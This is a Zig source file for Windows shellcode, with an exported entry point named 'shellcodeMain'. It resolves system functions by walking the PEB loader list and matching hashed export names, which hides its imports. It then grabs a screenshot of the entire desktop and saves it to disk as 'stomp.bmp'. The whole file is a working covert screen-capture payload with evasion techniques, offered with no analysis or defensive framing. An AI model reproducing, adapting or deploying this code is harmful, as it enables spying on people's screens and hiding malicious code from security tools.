const std = @import("std");

const WINAPI = std.builtin.CallingConvention.winapi;
const HANDLE = *anyopaque;
const HWND = *anyopaque;
const HDC = *anyopaque;
const HBITMAP = *anyopaque;
const HGDIOBJ = *anyopaque;

// Data Structures
const LIST_ENTRY = extern struct { Flink: *LIST_ENTRY, Blink: *LIST_ENTRY };
const UNICODE_STRING = extern struct { Length: u16, MaximumLength: u16, Buffer: ?[*:0]const u16 };
const PEB_LDR_DATA = extern struct { Length: u32, Initialized: u32, SsHandle: ?*anyopaque, InLoadOrderModuleList: LIST_ENTRY, InMemoryOrderModuleList: LIST_ENTRY, InInitializationOrderModuleList: LIST_ENTRY };
const LDR_DATA_TABLE_ENTRY = extern struct { InLoadOrderLinks: LIST_ENTRY, InMemoryOrderLinks: LIST_ENTRY, InInitializationOrderLinks: LIST_ENTRY, DllBase: ?*anyopaque, EntryPoint: ?*anyopaque, SizeOfImage: u32, FullDllName: UNICODE_STRING, BaseDllName: UNICODE_STRING, Flags: u32 };
const PEB = extern struct { InheritedAddressSpace: u8, ReadImageFileExecOptions: u8, BeingDebugged: u8, BitField: u8, Reserved1: u32, Mutant: ?*anyopaque, ImageBaseAddress: ?*anyopaque, Ldr: *PEB_LDR_DATA, ProcessParameters: ?*anyopaque, Reserved2: [228]u8, NtGlobalFlag: u32 };

const IMAGE_DOS_HEADER = extern struct { e_magic: u16, e_cblp: u16, e_cp: u16, e_crlc: u16, e_cparhdr: u16, e_minalloc: u16, e_maxalloc: u16, e_ss: u16, e_sp: u16, e_csum: u16, e_ip: u16, e_cs: u16, e_lfarlc: u16, e_ovno: u16, e_res: [4]u16, e_oemid: u16, e_oeminfo: u16, e_res2: [10]u16, e_lfanew: i32 };
const IMAGE_DATA_DIRECTORY = extern struct { VirtualAddress: u32, Size: u32 };
const IMAGE_FILE_HEADER = extern struct { Machine: u16, NumberOfSections: u16, TimeDateStamp: u32, PointerToSymbolTable: u32, NumberOfSymbols: u32, SizeOfOptionalHeader: u16, Characteristics: u16 };
const IMAGE_OPTIONAL_HEADER64 = extern struct { Magic: u16, MajorLinkerVersion: u8, MinorLinkerVersion: u8, SizeOfCode: u32, SizeOfInitializedData: u32, SizeOfUninitializedData: u32, AddressOfEntryPoint: u32, BaseOfCode: u32, ImageBase: u64, SectionAlignment: u32, FileAlignment: u32, MajorOperatingSystemVersion: u16, MinorOperatingSystemVersion: u16, MajorImageVersion: u16, MinorImageVersion: u16, MajorSubsystemVersion: u16, MinorSubsystemVersion: u16, Win32VersionValue: u32, SizeOfImage: u32, SizeOfHeaders: u32, CheckSum: u32, Subsystem: u16, DllCharacteristics: u16, SizeOfStackReserve: u64, SizeOfStackCommit: u64, SizeOfHeapReserve: u64, SizeOfHeapCommit: u64, LoaderFlags: u32, NumberOfRvaAndSizes: u32, DataDirectory: [16]IMAGE_DATA_DIRECTORY };
const IMAGE_NT_HEADERS64 = extern struct { Signature: u32, FileHeader: IMAGE_FILE_HEADER, OptionalHeader: IMAGE_OPTIONAL_HEADER64 };
const IMAGE_EXPORT_DIRECTORY = extern struct { Characteristics: u32, TimeDateStamp: u32, MajorVersion: u16, MinorVersion: u16, Name: u32, Base: u32, NumberOfFunctions: u32, NumberOfNames: u32, AddressOfFunctions: u32, AddressOfNames: u32, AddressOfNameOrdinals: u32 };

const BITMAPFILEHEADER = extern struct { bfType: u16, bfSize: u32, bfReserved1: u16, bfReserved2: u16, bfOffBits: u32 };
const BITMAPINFOHEADER = extern struct { biSize: u32, biWidth: i32, biHeight: i32, biPlanes: u16, biBitCount: u16, biCompression: u32, biSizeImage: u32, biXPelsPerMeter: i32, biYPelsPerMeter: i32, biClrUsed: u32, biClrImportant: u32 };
const RGBQUAD = extern struct { rgbBlue: u8, rgbGreen: u8, rgbRed: u8, rgbReserved: u8 };
const BITMAPINFO = extern struct { bmiHeader: BITMAPINFOHEADER, bmiColors: [1]RGBQUAD };

// Prototypes
const LOAD_LIB = *const fn ([*:0]const u16) callconv(WINAPI) ?HANDLE;
const GET_DC = *const fn (?HWND) callconv(WINAPI) ?HDC;
const RELEASE_DC = *const fn (?HWND, HDC) callconv(WINAPI) i32;
const CREATE_COMPATIBLE_DC = *const fn (?HDC) callconv(WINAPI) ?HDC;
const CREATE_COMPATIBLE_BITMAP = *const fn (HDC, i32, i32) callconv(WINAPI) ?HBITMAP;
const SELECT_OBJECT = *const fn (HDC, HGDIOBJ) callconv(WINAPI) ?HGDIOBJ;
const BIT_BLT = *const fn (HDC, i32, i32, i32, i32, HDC, i32, i32, u32) callconv(WINAPI) i32;
const DELETE_DC = *const fn (HDC) callconv(WINAPI) i32;
const DELETE_OBJECT = *const fn (HGDIOBJ) callconv(WINAPI) i32;
const GET_DIBITS = *const fn (HDC, HBITMAP, u32, u32, ?*anyopaque, *BITMAPINFO, u32) callconv(WINAPI) i32;
const CREATE_FILE = *const fn ([*:0]const u16, u32, u32, ?*anyopaque, u32, u32, ?HANDLE) callconv(WINAPI) HANDLE;
const WRITE_FILE = *const fn (HANDLE, ?*const anyopaque, u32, ?*u32, ?*anyopaque) callconv(WINAPI) i32;
const CLOSE_HANDLE = *const fn (HANDLE) callconv(WINAPI) i32;
const GET_DESKTOP_WINDOW = *const fn () callconv(WINAPI) HWND;
const GET_WINDOW_DC = *const fn (?HWND) callconv(WINAPI) ?HDC;
const GET_SYSTEM_METRICS = *const fn (i32) callconv(WINAPI) i32;
const VIRTUAL_ALLOC = *const fn (?*anyopaque, usize, u32, u32) callconv(WINAPI) ?*anyopaque;
const VIRTUAL_FREE = *const fn (?*anyopaque, usize, u32) callconv(WINAPI) i32;

// Hashing Functions
inline fn additiveHash(name: [*:0]const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    var i: usize = 0;
    while (name[i] != 0) : (i += 1) {
        h = h +% @as(u32, name[i]);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

inline fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

inline fn getPEB() *const PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]" : [peb] "=r" (-> *const PEB));
}

fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        if (entry.BaseDllName.Buffer == null) continue;
        const dll_name = entry.BaseDllName.Buffer.?[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            const base = @intFromPtr(entry.DllBase);
            const dos = @as(*const IMAGE_DOS_HEADER, @ptrFromInt(base));
            const nt = @as(*const IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
            const export_dir_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
            if (export_dir_rva == 0) continue;
            const export_dir = @as(*const IMAGE_EXPORT_DIRECTORY, @ptrFromInt(base + export_dir_rva));
            const name_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(base + export_dir.AddressOfNameOrdinals));
            
            for (0..export_dir.NumberOfNames) |i| {
                const func_name = @as([*:0]const u8, @ptrFromInt(base + name_rvas[i]));
                if (additiveHash(func_name) == func_hash) {
                    return @ptrFromInt(base + func_rvas[ordinals[i]]);
                }
            }
        }
    }
    return null;
}

export fn shellcodeMain() callconv(.c) void {
    const kernel32_str = [_]u16{ 'k', 'e', 'r', 'n', 'e', 'l', '3', '2', '.', 'd', 'l', 'l' };
    const user32_str = [_]u16{ 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l' };
    const gdi32_str = [_]u16{ 'g', 'd', 'i', '3', '2', '.', 'd', 'l', 'l' };

    const hk32 = additiveHashCI16(&kernel32_str);
    const hu32 = additiveHashCI16(&user32_str);
    const hg32 = additiveHashCI16(&gdi32_str);

    // Get LoadLibraryW to ensure user32/gdi32 are loaded
    const loadlib_str = [_:0]u8{ 'L', 'o', 'a', 'd', 'L', 'i', 'b', 'r', 'a', 'r', 'y', 'W' };
    const pLoadLibraryW: LOAD_LIB = @ptrCast(resolveAPI(hk32, additiveHash(&loadlib_str)) orelse return);
    
    const user32_z = [_:0]u16{ 'u', 's', 'e', 'r', '3', '2', '.', 'd', 'l', 'l' };
    _ = pLoadLibraryW(&user32_z);
    
    const gdi32_z = [_:0]u16{ 'g', 'd', 'i', '3', '2', '.', 'd', 'l', 'l' };
    _ = pLoadLibraryW(&gdi32_z);

    const virtalloc_str = [_:0]u8{ 'V', 'i', 'r', 't', 'u', 'a', 'l', 'A', 'l', 'l', 'o', 'c' };
    const pVirtualAlloc: VIRTUAL_ALLOC = @ptrCast(resolveAPI(hk32, additiveHash(&virtalloc_str)) orelse return);
    const virtfree_str = [_:0]u8{ 'V', 'i', 'r', 't', 'u', 'a', 'l', 'F', 'r', 'e', 'e' };
    const pVirtualFree: VIRTUAL_FREE = @ptrCast(resolveAPI(hk32, additiveHash(&virtfree_str)) orelse return);
    const createfilew_str = [_:0]u8{ 'C', 'r', 'e', 'a', 't', 'e', 'F', 'i', 'l', 'e', 'W' };
    const pCreateFileW: CREATE_FILE = @ptrCast(resolveAPI(hk32, additiveHash(&createfilew_str)) orelse return);
    const writefile_str = [_:0]u8{ 'W', 'r', 'i', 't', 'e', 'F', 'i', 'l', 'e' };
    const pWriteFile: WRITE_FILE = @ptrCast(resolveAPI(hk32, additiveHash(&writefile_str)) orelse return);
    const closehandle_str = [_:0]u8{ 'C', 'l', 'o', 's', 'e', 'H', 'a', 'n', 'd', 'l', 'e' };
    const pCloseHandle: CLOSE_HANDLE = @ptrCast(resolveAPI(hk32, additiveHash(&closehandle_str)) orelse return);

    const getdesktop_str = [_:0]u8{ 'G', 'e', 't', 'D', 'e', 's', 'k', 't', 'o', 'p', 'W', 'i', 'n', 'd', 'o', 'w' };
    const pGetDesktopWindow: GET_DESKTOP_WINDOW = @ptrCast(resolveAPI(hu32, additiveHash(&getdesktop_str)) orelse return);
    const getwindowdc_str = [_:0]u8{ 'G', 'e', 't', 'W', 'i', 'n', 'd', 'o', 'w', 'D', 'C' };
    const pGetWindowDC: GET_WINDOW_DC = @ptrCast(resolveAPI(hu32, additiveHash(&getwindowdc_str)) orelse return);
    const releasedc_str = [_:0]u8{ 'R', 'e', 'l', 'e', 'a', 's', 'e', 'D', 'C' };
    const pReleaseDC: RELEASE_DC = @ptrCast(resolveAPI(hu32, additiveHash(&releasedc_str)) orelse return);
    const getsysmetrics_str = [_:0]u8{ 'G', 'e', 't', 'S', 'y', 's', 't', 'e', 'm', 'M', 'e', 't', 'r', 'i', 'c', 's' };
    const pGetSystemMetrics: GET_SYSTEM_METRICS = @ptrCast(resolveAPI(hu32, additiveHash(&getsysmetrics_str)) orelse return);

    const createcompdc_str = [_:0]u8{ 'C', 'r', 'e', 'a', 't', 'e', 'C', 'o', 'm', 'p', 'a', 't', 'i', 'b', 'l', 'e', 'D', 'C' };
    const pCreateCompatibleDC: CREATE_COMPATIBLE_DC = @ptrCast(resolveAPI(hg32, additiveHash(&createcompdc_str)) orelse return);
    const createcompbmp_str = [_:0]u8{ 'C', 'r', 'e', 'a', 't', 'e', 'C', 'o', 'm', 'p', 'a', 't', 'i', 'b', 'l', 'e', 'B', 'i', 't', 'm', 'a', 'p' };
    const pCreateCompatibleBitmap: CREATE_COMPATIBLE_BITMAP = @ptrCast(resolveAPI(hg32, additiveHash(&createcompbmp_str)) orelse return);
    const selectobj_str = [_:0]u8{ 'S', 'e', 'l', 'e', 'c', 't', 'O', 'b', 'j', 'e', 'c', 't' };
    const pSelectObject: SELECT_OBJECT = @ptrCast(resolveAPI(hg32, additiveHash(&selectobj_str)) orelse return);
    const bitblt_str = [_:0]u8{ 'B', 'i', 't', 'B', 'l', 't' };
    const pBitBlt: BIT_BLT = @ptrCast(resolveAPI(hg32, additiveHash(&bitblt_str)) orelse return);
    const deletedc_str = [_:0]u8{ 'D', 'e', 'l', 'e', 't', 'e', 'D', 'C' };
    const pDeleteDC: DELETE_DC = @ptrCast(resolveAPI(hg32, additiveHash(&deletedc_str)) orelse return);
    const deleteobj_str = [_:0]u8{ 'D', 'e', 'l', 'e', 't', 'e', 'O', 'b', 'j', 'e', 'c', 't' };
    const pDeleteObject: DELETE_OBJECT = @ptrCast(resolveAPI(hg32, additiveHash(&deleteobj_str)) orelse return);
    const getdibits_str = [_:0]u8{ 'G', 'e', 't', 'D', 'I', 'B', 'i', 't', 's' };
    const pGetDIBits: GET_DIBITS = @ptrCast(resolveAPI(hg32, additiveHash(&getdibits_str)) orelse return);

    // --- Take Screenshot Logic ---
    const hDesktop = pGetDesktopWindow();
    const hdcScreen = pGetWindowDC(hDesktop) orelse return;
    
    const nWidth = pGetSystemMetrics(0); // SM_CXSCREEN
    const nHeight = pGetSystemMetrics(1); // SM_CYSCREEN

    const hdcMemDC = pCreateCompatibleDC(hdcScreen) orelse return;
    const hbmScreen = pCreateCompatibleBitmap(hdcScreen, nWidth, nHeight) orelse return;
    
    _ = pSelectObject(hdcMemDC, hbmScreen);
    _ = pBitBlt(hdcMemDC, 0, 0, nWidth, nHeight, hdcScreen, 0, 0, 0x00CC0020); // SRCCOPY

    var bmi: BITMAPINFO = undefined;
    @memset(std.mem.asBytes(&bmi), 0);
    bmi.bmiHeader.biSize = @sizeOf(BITMAPINFOHEADER);
    bmi.bmiHeader.biWidth = nWidth;
    bmi.bmiHeader.biHeight = nHeight;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = 24;
    bmi.bmiHeader.biCompression = 0; // BI_RGB

    const scanline_bits = nWidth * 24 + 31;
    const aligned_scanline = @divTrunc(scanline_bits, 32) * 4;
    const dwBmpSize = @as(usize, @intCast(aligned_scanline)) * @as(usize, @intCast(nHeight));
    
    // Allocate memory using VirtualAlloc
    const pPixels = pVirtualAlloc(null, dwBmpSize, 0x1000 | 0x2000, 0x04) orelse return; // MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE

    _ = pGetDIBits(hdcMemDC, hbmScreen, 0, @intCast(nHeight), pPixels, &bmi, 0);

    var bfh: BITMAPFILEHEADER = undefined;
    bfh.bfType = 0x4D42; // 'BM'
    bfh.bfOffBits = @sizeOf(BITMAPFILEHEADER) + @sizeOf(BITMAPINFOHEADER);
    bfh.bfSize = @as(u32, @intCast(bfh.bfOffBits)) + @as(u32, @intCast(dwBmpSize));
    bfh.bfReserved1 = 0;
    bfh.bfReserved2 = 0;

    const filename = [_:0]u16{ 's', 't', 'o', 'm', 'p', '.', 'b', 'm', 'p' };
    const hFile = pCreateFileW(&filename, 0x40000000, 1, null, 2, 128, null); // GENERIC_WRITE, FILE_SHARE_READ, CREATE_ALWAYS
    if (@intFromPtr(hFile) != @as(usize, 0xFFFFFFFFFFFFFFFF)) { // INVALID_HANDLE_VALUE
        _ = pWriteFile(hFile, &bfh, @sizeOf(BITMAPFILEHEADER), null, null);
        _ = pWriteFile(hFile, &bmi.bmiHeader, @sizeOf(BITMAPINFOHEADER), null, null);
        _ = pWriteFile(hFile, pPixels, @as(u32, @intCast(dwBmpSize)), null, null);
        _ = pCloseHandle(hFile);
    }

    _ = pVirtualFree(pPixels, 0, 0x8000); // MEM_RELEASE
    _ = pDeleteObject(hbmScreen);
    _ = pDeleteDC(hdcMemDC);
    _ = pReleaseDC(hDesktop, hdcScreen);
}
